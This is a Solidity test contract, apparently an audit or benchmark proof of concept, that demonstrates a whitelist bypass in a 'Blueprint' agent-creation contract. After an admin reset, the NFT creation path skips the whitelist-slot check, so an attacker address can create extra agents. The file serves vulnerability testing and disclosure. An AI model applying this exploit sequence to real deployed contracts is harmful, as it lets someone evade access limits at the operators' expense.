// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L12_r1 is ExhibitHarness {
    address attacker;
    MockERC721 nft;

    function _setupState() private {
        attacker = makeAddr("attacker");
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // owner calls resetAgentCreationStatus

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker, 3);

        // owner promotes attacker to whitelist user (normal setup)
        blueprint.addWhitelistAddress(attacker);
    }

    function _whitelistCreate(bytes32 pid, uint256 tokenId) private returns (bytes32 rid) {
        vm.prank(attacker);
        rid = blueprint.createAgentWithWhitelistUsers(pid, "prop", dummyAddress, "https://crestal", tokenId);
    }

    function exploit() internal override {
        _setupState();

        // 1) attacker consumes the whitelist slot (agent #1)
        bytes32 rid1 = _whitelistCreate(bytes32("proj1"), 1);
        assertTrue(rid1 != 0, "first whitelist agent failed");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "status should be Pickup"); // 2 = Pickup

        // 2) owner resets creation status (admin action)
        blueprint.resetAgentCreationStatus(attacker, 1);
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "status should be Issued after reset"); // 1 = Issued

        // 3) attacker creates agent #2 via the NFT path, which performs no whitelist
        //    status check and never marks the whitelist slot as consumed
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (bytes32("proj2"), "prop", dummyAddress, "https://crestal", 2)
        );
        bool ok = _bypass("nftPathSkipsWhitelistSlot", address(blueprint), data);
        assertTrue(ok, "createAgentWithNFT failed");

        // harmful outcome: whitelist slot still unconsumed after NFT-path creation
        assertEq(
            uint256(blueprint.whitelistUsers(attacker)),
            1,
            "NFT path consumed whitelist slot unexpectedly"
        );

        // 4) attacker can therefore create yet another agent via the whitelist path (agent #3)
        bytes32 rid3 = _whitelistCreate(bytes32("proj3"), 3);
        assertTrue(rid3 != 0, "extra whitelist agent blocked: no bypass");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != 0, "attacker has multiple deployment requests"
        );
    }
}
